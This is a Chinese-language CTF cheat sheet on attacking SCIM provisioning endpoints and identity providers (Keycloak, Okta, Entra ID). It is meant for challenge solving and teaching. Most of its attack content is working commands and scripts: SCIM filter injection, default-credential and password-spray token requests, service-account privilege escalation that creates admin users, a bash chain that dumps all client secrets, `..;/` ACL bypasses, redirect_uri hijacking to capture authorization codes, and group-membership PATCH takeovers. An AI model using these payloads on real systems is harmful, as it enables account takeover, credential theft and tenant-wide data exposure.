---
title: CTF Web - SCIM 供应与 IdP（Keycloak / Okta / Entra ID）
categories: ["web"]
topics:
  - SCIM 2.0 协议与 filter 注入
  - Keycloak realm 端点与 admin 绕过
  - Service Account 角色提权链
  - Okta Entra 多租户与 redirect_uri 缺陷
signals:
  - /scim/v2/Users 返回 RFC 7643 schema 的 JSON
  - 响应含 urn:ietf:params:scim:api:messages:2.0:ListResponse
  - /realms/ 路径或 keycloak.js 静态资源
  - 登录跳转 URL 含 redirect_uri 且可控
  - Bearer token 任意值也能通过 SCIM 鉴权
  - OIDC discovery 文档暴露 authorization_endpoint
load_when: 目标出现 /scim/v2、/realms/、/oauth2/v1/token、/common/oauth2/v2.0/token 等 IdP 路径，或应用通过 SCIM 同步用户
---

# CTF Web - SCIM 供应与 IdP（Keycloak / Okta / Entra ID）

> **适用版本**：SCIM 2.0（RFC 7643/7644）、Keycloak 16–26、Okta API v1、Microsoft Entra ID v2.0 端点
> **最后更新**：2026-12-08
> **覆盖**：SCIM 供应接口的攻击面、Keycloak realm/admin 端点与提权链、Okta 与 Entra 的 OAuth 配置缺陷
> **参考**：RFC 7643、RFC 7644、Keycloak Server Administration Guide、Okta SCIM Reference、Microsoft identity platform docs

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

SCIM（System for Cross-domain Identity Management）是 IdP 向应用"供应"（provision）用户与组的标准协议，跑在 HTTP 上，媒体类型 `application/scim+json`。CTF 里它通常出现在两类场景：一是题目直接给了个"用户同步服务"，让你从普通用户爬到 admin；二是给了 Keycloak/Okta 的登录页，要你从 OIDC 配置缺陷或默认凭据进去。

识别 SCIM 最硬的信号是响应结构：列表返回 `{"schemas":["urn:ietf:params:scim:api:messages:2.0:ListResponse"],"totalResults":N,"Resources":[...]}`，单个资源返回 `{"schemas":["urn:ietf:params:scim:schemas:core:2.0:User"],...}`。`/scim/v2/ServiceProviderConfig` 是能力自描述端点，很多实现忘了鉴权就直接暴露支持的 patch/filter/bulk 能力与最大结果数。

Keycloak 的识别锚点是 `/realms/<realm>/.well-known/openid-configuration`（realm 名可从登录页表单 action 或 `keycloak.js` 的 `authServerUrl` 里读到）与 `/resources/<version>/js/keycloak.js` 静态资源。默认 `master` realm 的管理控制台在 `/admin/`，而老版本挂在 `/auth/admin/`。

Okta 的锚点是 `*.okta.com` 域、`/oauth2/default/v1/authorize`、`/api/v1/users`。Entra 的锚点是 `login.microsoftonline.com/<tenant>/oauth2/v2.0/...` 与 `/<tenant>/v2.0/.well-known/openid-configuration`。

| 响应特征 | 推断 |
|---|---|
| `urn:ietf:params:scim:api:messages:2.0:ListResponse` | 标准 SCIM 2.0 端点，可试 filter 注入 |
| `/scim/v2/ServiceProviderConfig` 200 且无 token | SCIM 未鉴权，直接枚举 Users/Groups |
| 401 但带 `WWW-Authenticate: Bearer` | 需 token；试任意值看是否只校验存在性 |
| `{"error":"invalid_token"}` 但 filter 仍执行 | 鉴权与查询分离，filter 注入可行 |
| 302 到 `/realms/<realm>/protocol/openid-connect/auth` | Keycloak，读 discovery 拿端点 |
| `keycloak.js` 含 `authServerUrl` | 可提取 realm 名与 base URL |
| 登录页 form action 含 `redirect_uri` 且原样回显 | OAuth 跳转可控，试 redirect_uri 通配 |
| `AADSTS50011` / `AADSTS65001` 错误码 | Entra ID，错误码直接暴露 app 注册问题 |
| `/admin/` 403 但 `/admin/..;/` 200 | 反向代理路径规范化差异，可绕 ACL |

## 核心知识点

### SCIM 2.0 资源模型与端点

核心资源是 `User` 与 `Group`，端点 `/scim/v2/Users`、`/scim/v2/Groups`（有的实现省略 `v2` 或加前缀如 `/api/scim/v2`）。`User` 的关键字段：`userName`（登录名，通常唯一）、`externalId`（IdP 侧主键）、`emails`、`active`、`groups`（只读）、`meta`（`resourceType`、`created`、`lastModified`、`version`、`location`）。

`Group` 的 `members` 是 `[{"value":"<user id>","display":"..."}]` 数组，`PATCH` 覆写它等于批量改成员关系。`meta.version` 是 ETag 风格的乐观锁，写操作应带 `If-Match`；很多实现不校验，攻击者可无视并发直接覆盖——这既是竞态利用点，也让"先读后改"的审计日志对不上。

`/ServiceProviderConfig` 返回 `patch`、`bulk`、`filter`、`changePassword`、`sort`、`etag` 的支持情况与 `filter.maxResults`。`/ResourceTypes` 与 `/Schemas` 返回完整 schema，能告诉你这个实现到底认哪些字段——自定义扩展字段常是越权的入口。

### SCIM filter 语法与注入

`filter` 查询参数语法为 `<attr> <op> "<value>"`，操作符：`eq`、`ne`、`co`（contains）、`sw`（startsWith）、`ew`、`gt`、`ge`、`lt`、`le`、`pr`（present）。逻辑组合用 `and`/`or`/`not` 与括号。

典型注入：应用把用户输入拼进 filter 字符串，攻击者用 `"` 闭合再 `or` 扩权。

```
GET /scim/v2/Users?filter=userName eq "alice"
→ GET /scim/v2/Users?filter=userName eq "x" or userName pr
→ GET /scim/v2/Users?filter=userName eq "x" or externalId eq "admin-id"
→ GET /scim/v2/Users?filter=userName sw "a" and active eq true
```

若后端把 filter 翻成 SQL/LDAP，`or 1 eq 1`、`or true` 这类恒真式会把整个租户的用户倒出来。翻成 LDAP 时注意 `*)(uid=*` 这类注入会让 filter 变成通配查询。翻成 SQL 时单引号可能直接被转义，此时改用 SCIM 自身的 `pr` 操作符做"全量导出"更稳。

### Keycloak 端点与认证

realm 级端点：`/realms/<realm>/protocol/openid-connect/auth|token|userinfo|logout|certs`，元数据在 `/realms/<realm>/.well-known/openid-configuration`。管理 REST 在 `/admin/realms/<realm>/users`，需 `master` realm 的 admin token 或带 `realm-management` 权限的 service account token。

拿 token 的三种姿势：password grant（`grant_type=password&client_id=admin-cli&username=admin&password=...`）、client_credentials（`grant_type=client_credentials&client_id=<confidential client>&client_secret=...`）、以及浏览器 flow 拿 code 再换。`admin-cli` 是 public client，默认开启 direct access grant，这让密码爆破/喷洒成为可能。

默认 `admin`/`admin` 在容器镜像里由 `KEYCLOAK_ADMIN`/`KEYCLOAK_ADMIN_PASSWORD` 环境变量设置，未设置时旧版本会创建默认管理员。`registration allowed` 打开时 `/realms/<realm>/protocol/openid-connect/registrations` 可自助注册，注册后的用户若被默认 role 赋予了 `manage-users` 就直达提权。

### Service Account 提权链

 confidential client 开启 `Service Accounts Enabled` 后，可用 `client_credentials` 换到该 client 的 service account token。这个 token 的权限完全取决于 client 被授予的 **service account roles**。若授予了 `realm-management` 下的 `manage-users`（或 `manage-clients`、`realm-admin`），攻击者就能：

1. `POST /admin/realms/<realm>/users` 建新用户；
2. `PUT /admin/realms/<realm>/users/<id>/groups/<gid>` 加进 admin 组；
3. 或直接 `POST /admin/realms/<realm>/users/<id>/role-mappings/realm` 赋 `admin` role。

更隐蔽的一条：`manage-clients` 可以给已有 client 加 `redirect_uri` 或改 `web_origins`，把 OIDC 流劫持到自己域；`manage-identity-providers` 可插入恶意 IdP 做账号伪造。

```bash
# 1) 用泄露的 client secret 换 token
curl -s -X POST "$KC/realms/$R/protocol/openid-connect/token" \
  -d "grant_type=client_credentials&client_id=$CID&client_secret=$SEC"
# 2) 用 token 建 admin 用户
curl -s -X POST "$KC/admin/realms/$R/users" \
  -H "Authorization: Bearer $AT" -H 'Content-Type: application/json' \
  -d '{"username":"pwn","enabled":true,"credentials":[{"type":"password","value":"P@ss1","temporary":false}]}'
# 3) 赋 realm-admin
curl -s -X POST "$KC/admin/realms/$R/users/$UID/role-mappings/realm" \
  -H "Authorization: Bearer $AT" -H 'Content-Type: application/json' \
  -d '[{"id":"<realm-admin-role-id>","name":"admin"}]'
```

### Okta 与 Entra 的 OAuth 配置缺陷

**Okta**：`/oauth2/v1/token` 换 token，`/oauth2/default/v1/authorize` 走授权码。常见缺陷是 `redirect_uri` 配了通配（`https://app.example.com/*`）或允许子路径，攻击者用自己的子域/路径收 code。`/api/v1/users?filter=` 支持 SCIM 风格 filter，配合弱 token 可枚举；`/api/v1/apps` 未授权会泄漏所有 app 的 client_id 与 redirect_uri 白名单。

**Entra ID**：`https://login.microsoftonline.com/<tenant>/oauth2/v2.0/token`，把 `<tenant>` 换成 `common`、`organizations` 或**另一个租户 ID** 是核心测试点。多租户应用若未校验 `tid` claim，A 租户用户能拿到面向 B 租户资源的 token（跨租户混淆）。另一个著名问题是 `email` claim 可变：用户在租户里改自己的 `mail` 属性为 victim 邮箱，依赖 `email` 做账号关联的应用就被接管（业界称 nOAuth 一类）。

```bash
# Entra：tenant 替换探测
curl -s -X POST 'https://login.microsoftonline.com/common/oauth2/v2.0/token' \
  -d "grant_type=client_credentials&client_id=$CID&client_secret=$SEC&scope=https://graph.microsoft.com/.default"
# 观察返回 token 的 tid/oid，判断是否跨租户
```

### token 结构与供应时序

拿到 access token 后先解 JWT 再动手。Keycloak 的 token 里 `realm_access.roles` 是 realm 级角色，`resource_access.<client>.roles` 是 client 级角色，`scope` 字段决定能调哪些 API；`azp` 是签发该 token 的 client，`typ` 区分 `Bearer` 与 `ID`。Okta 的 token 用 `scp` 数组表达 scope，`cid` 是 client id，`sub` 是用户。Entra 的 token 里 `tid` 是租户、`oid` 是对象 id、`roles` 是 app role、`scp` 是委派权限。

判权顺序：先看 `exp` 是否过期，再看 `realm_access.roles` 有没有 `admin`/`realm-admin`，再看 `resource_access` 里目标 client 的 `manage-users`，最后试 `GET /admin/realms/<realm>/users?max=1` 做实证——不要只凭字段推断，很多实现把授权放在端点侧而非 token 侧。SCIM 侧的 token 往往没有 `scope`，只有「是不是这个租户的供应 token」，所以判权要靠试写而不是读 claim。

SCIM 供应本身也不是"写一条记录"这么简单，中间有 IdP 侧事件 → 队列 → 应用侧 reconcile 的时序。若应用的 reconcile 是「按 `externalId` 查无则建、有则更新」，攻击者可以先把自己的 `externalId` 改成 victim 的值，等服务端下次同步就把 victim 的资源指向自己；反过来也可以抢注一个尚未被同步的 `externalId`，让真正的用户后续同步时被合并到攻击者账号。

`meta.version` 的乐观锁本意是防这种乱序，但实现常出两种错：一是写操作不校验 `If-Match`（直接覆盖），二是校验了却用 `lastModified` 的秒级时间戳做版本（同秒内两次写不冲突）。CTF 里若看到 PATCH 成功但 409 不出现，基本可以判定版本校验形同虚设。

## 攻击链与解题流程

### Step 1：定位 IdP 与供应端点

> **目的**：确定目标是 SCIM 服务、Keycloak 还是云 IdP，拿到 base URL 与 realm/tenant。
> **命令**：`curl -s T/scim/v2/ServiceProviderConfig`；`curl -s T/realms/master/.well-known/openid-configuration`；抓登录页看 form action 与 `redirect_uri`。
> **失败分支**：`/scim/v2` 404 时试 `/scim/v1`、`/api/scim/v2`、`/Users`；Keycloak 老版本把全部路径挂在 `/auth/` 前缀下。

### Step 2：鉴权面探测

> **目的**：判断 SCIM 是否裸奔、token 是否只校验存在性、Keycloak 是否允许 direct grant。
> **命令**：带 `Authorization: Bearer test` 再请求一次；`curl -s -X POST T/realms/$R/protocol/openid-connect/token -d 'grant_type=password&client_id=admin-cli&username=admin&password=admin'`。
> **失败分支**：返回 `invalid_client` 说明 `admin-cli` 关了 direct grant，转 Step 3 从应用配置里找 client secret；返回 `invalid_grant` 说明用户名密码错，改喷洒 `admin`/`administrator` + 弱口令。

### Step 3：SCIM filter 注入扩权

> **目的**：从"只能看自己"变成"能看全租户"，并定位 admin 用户的 id/externalId。
> **命令**：`?filter=userName eq "x" or userName pr`；`?filter=userName eq "x" or externalId eq "<known-admin>"`；`?filter=emails.value co "@target.com"`。
> **失败分支**：`invalidFilter` 说明有语法校验，改用 `sw`/`co` 做前缀猜测；只返回自己时检查是否后端强制注入 `and id eq <me>`，此时转向 Step 4。

### Step 4：写入面利用

> **目的**：改自己的属性或组成员关系，拿到 admin。
> **命令**：`PATCH /scim/v2/Users/<me>` 带 `{"Operations":[{"op":"replace","path":"userName","value":"admin"}]}`；或 `PATCH /scim/v2/Groups/<admin-gid>` 覆写 `members` 加入自己；不带 `If-Match` 绕过 `meta.version`。
> **失败分支**：`400 mutability` 说明字段只读，改试 `externalId`（常可写且被下游当主键）；`403` 说明有 scope 校验，回 Step 2 找带 `manage-users` 的 token。

### Step 5：Keycloak 管理面落地

> **目的**：拿到 realm 管理权限并读出 flag/其他用户凭据。
> **命令**：`..;/` 绕过前置 ACL 访问 `/admin/`；用 service account token 打 `/admin/realms/$R/users`；从 `/admin/realms/$R/clients` 拿全部 client secret。
> **失败分支**：`..;/` 被 normalize 掉时试 `%2e%2e%3b/`、`/admin/..%3b/`、双写 `..;/..;/`；管理面彻底不可达时改从 OIDC 流做 `redirect_uri` 劫持拿 code。

### Step 6：OIDC 流转 token 与横移

> **目的**：从应用侧拿到可用的 access token，访问下游 API。
> **命令**：构造 `/realms/$R/protocol/openid-connect/auth?client_id=$CID&redirect_uri=<attacker>&response_type=code&scope=openid`，收 code 后 `POST .../token` 换 token；Entra 侧替换 tenant 段观察 `tid`。
> **失败分支**：`Invalid parameter: redirect_uri` 说明白名单严格，改试路径穿越式 `https://legit/callback/../../evil`、子域 `https://legit.attacker.tld`、以及 `http://` 与 `https://` 混用。

## 常见变体与绕过

| 变体 | 触发条件 | 关键手法 | 备注 |
|---|---|---|---|
| filter 恒真注入 | 应用拼接 filter 字符串 | `userName eq "x" or userName pr` | `pr` 比 `or 1 eq 1` 更通用 |
| filter 大小写折叠 | 后端做 lower() 归一 | 注册 `Admin` 与已有 `admin` 冲突 | 多数实现唯一性校验不分大小写 |
| `externalId` 抢占 | 下游按 externalId 关联账号 | PATCH 自己的 `externalId` 为 victim 的值 | 常无唯一性校验 |
| `meta.version` 乐观锁绕过 | 写操作要求 `If-Match` | 省略 `If-Match` 或发 `*` | 不校验时直接覆盖 |
| `members` 批量覆写 | Group PATCH 支持 `replace` | `path: "members"` 整体换成本人 | 比逐个 add 更稳 |
| Bearer 只校验存在 | 中间件只判 header 非空 | 任意字符串当 token | 常见于自研 SCIM 网关 |
| Keycloak `..;/` 绕过 | 前置 nginx/网关按前缀 deny | `/admin/..;/` 或 `/auth/admin/..;/` | Tomcat 矩阵参数语义差异 |
| 老版本 `/auth/` 前缀 | Keycloak <17 默认 base path | 所有端点加 `/auth` 前缀 | 新版可配 `KC_HTTP_RELATIVE_PATH` |
| redirect_uri 通配 | Okta/Entra 配了 `*` 或子路径 | `https://app.example.com/evil` 收 code | 子路径匹配是重灾区 |
| Entra tenant 替换 | 多租户 app 未校验 `tid` | `common` → 目标租户 ID | 看返回 token 的 `tid` |
| 自助注册 + 默认角色 | `registration allowed: true` | 注册即得 `manage-users` | 查 `default-roles-<realm>` |
| `ServiceProviderConfig` 泄漏 | 端点未鉴权 | 读 `filter.maxResults` 做分页拖库 | 顺带确认 patch/bulk 支持 |

## 工具与脚本模板

| 工具 | 版本 | 用途 |
|---|---|---|
| curl | 7.8x+ | 打 SCIM/OIDC 端点，构造 PATCH |
| jq | 1.6+ | 解析 ListResponse、提取 user id |
| keycloak-client / kcadm.sh | 与 KC 同版本 | 管理面操作，`kcadm.sh config credentials` |
| python-keycloak | 3.x | 脚本化 realm/user/client 操作 |
| Postman / Burp | 2023.x+ | 改 PATCH body、重放 OIDC 流 |
| oauth2c / oauthcli | 最新 | 走授权码流、测 redirect_uri |
| jwt_tool | 2.x | 解析 token 的 `tid`/`realm_access`/`scope` |
| scim2-cli / scim-proxy | 社区版 | 快速枚举 SCIM 资源 |

```python
# SCIM 枚举 + filter 注入探测
import requests, json, sys

BASE = sys.argv[1].rstrip("/")            # https://T/scim/v2
H = {"Authorization": "Bearer test", "Accept": "application/scim+json"}

def get(path):
    r = requests.get(BASE + path, headers=H, timeout=10)
    return r.status_code, r.text

probes = [
    "/ServiceProviderConfig",
    "/Users?count=100",
    '/Users?filter=userName eq "x" or userName pr',
    '/Users?filter=userName eq "x" or externalId pr',
    "/Groups?count=100",
]
for p in probes:
    code, body = get(p)
    print(f"[{code}] {p}")
    if code == 200:
        try:
            d = json.loads(body)
            print("  totalResults =", d.get("totalResults"))
            for res in d.get("Resources", [])[:5]:
                print("  -", res.get("id"), res.get("userName"), res.get("externalId"))
        except Exception:
            print("  ", body[:200])
```

```bash
# Keycloak：默认口令 -> admin token -> 建 admin 用户
KC=https://T; R=master
# 1) 试默认管理员
AT=$(curl -s -X POST "$KC/realms/$R/protocol/openid-connect/token" \
  -d 'grant_type=password&client_id=admin-cli&username=admin&password=admin' \
  | jq -r '.access_token // empty')
# 2) 枚举用户与 client
curl -s "$KC/admin/realms/$R/users?max=100" -H "Authorization: Bearer $AT" | jq -r '.[].username'
curl -s "$KC/admin/realms/$R/clients" -H "Authorization: Bearer $AT" \
  | jq -r '.[] | select(.secret != null) | "\(.clientId) \(.secret)"'
# 3) 路径穿越绕过前置 ACL
curl -s -o /dev/null -w '%{http_code}\n' "$KC/admin/..;/realms/$R/users"
```

```http
PATCH /scim/v2/Users/<my-id> HTTP/1.1
Host: target
Authorization: Bearer <token>
Content-Type: application/scim+json

{"schemas":["urn:ietf:params:scim:api:messages:2.0:PatchOp"],
 "Operations":[{"op":"replace","path":"userName","value":"admin"}]}
```

```http
PATCH /scim/v2/Groups/<admin-group-id> HTTP/1.1
Host: target
Authorization: Bearer <token>
Content-Type: application/scim+json

{"schemas":["urn:ietf:params:scim:api:messages:2.0:PatchOp"],
 "Operations":[{"op":"replace","path":"members",
   "value":[{"value":"<my-user-id>","display":"me"}]}]}
```

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
|---|---|---|
| 把 SCIM 当普通 REST | 发 JSON 不带 `schemas` 被 400 | 请求体必须含 `urn:ietf:params:scim:...` schema |
| 用 `application/json` 请求 | 415 或字段被忽略 | 改 `application/scim+json` |
| filter 注入没闭合引号 | `invalidFilter` | 先构造 `userName eq "a"` 确认语法，再追加 `or` |
| 忽略分页 | 只看到 100 个用户 | 读 `ServiceProviderConfig.filter.maxResults`，用 `startIndex`/`count` 翻页 |
| PATCH 的 `path` 写成 JSONPath | `400 invalidPath` | SCIM 用属性名或 `attr[filter].sub`，不是 `$.a.b` |
| 以为 401 就是没戏 | 换任意 token 仍 401 | 有些实现只对 `/Users` 鉴权，`/ServiceProviderConfig` 裸奔 |
| Keycloak 前缀搞错 | 所有端点 404 | <17 版本挂 `/auth/`；看 `keycloak.js` 里的 base URL |
| `..;/` 在浏览器里被吃掉 | 手工访问 404 | 用 curl `--path-as-is`，或 `%2e%2e%3b/` 编码 |
| Entra 换 tenant 仍报错 | `AADSTS50020` 用户不在租户 | 换 `organizations` 或 `common`，检查 app 是否 multi-tenant |
| 忽略 `externalId` 可写 | 改 userName 后登录失败 | 同步器按 `externalId` 关联，改它才是接管关键 |

## 进阶方向

- 研究 SCIM `bulk` 端点的原子性缺陷：部分实现半成功半失败，可绕过"先校验后写入"的顺序。
- 深挖 Keycloak 的 `Organizations` 特性（24+）与 `CVE-2023-6134` 一类成员提权，建立版本对照。
- 跟踪 OIDC 的 `request_uri`、`PAR`、`DPoP` 等扩展在旧实现里的校验缺口。
- 探索 Entra 的 `email` claim 可变问题（nOAuth 类）在真实应用账号关联逻辑中的复现路径。
- 把 SCIM 供应面与下游应用结合起来：供应 = 写用户属性，很多应用把属性当权限（如 `role`、`groups`）。

## 参考来源

1. [RFC 7643 - SCIM Core Schema](https://www.rfc-editor.org/rfc/rfc7643.html) — 访问于 2026-12-08
2. [RFC 7644 - SCIM Protocol](https://www.rfc-editor.org/rfc/rfc7644.html) — 访问于 2026-12-08
3. [Keycloak Server Administration Guide](https://www.keycloak.org/docs/latest/server_admin/) — 访问于 2026-12-08
4. [Keycloak Securing Applications and Services](https://www.keycloak.org/docs/latest/securing_apps/) — 访问于 2026-12-08
5. [Okta SCIM Reference](https://developer.okta.com/docs/reference/scim/) — 访问于 2026-12-08
6. [Okta Users API](https://developer.okta.com/docs/reference/api/users/) — 访问于 2026-12-08
7. [Microsoft Entra ID Documentation](https://learn.microsoft.com/en-us/entra/identity/) — 访问于 2026-12-08
8. [CVE-2023-6134 Detail](https://nvd.nist.gov/vuln/detail/CVE-2023-6134) — 访问于 2026-12-08
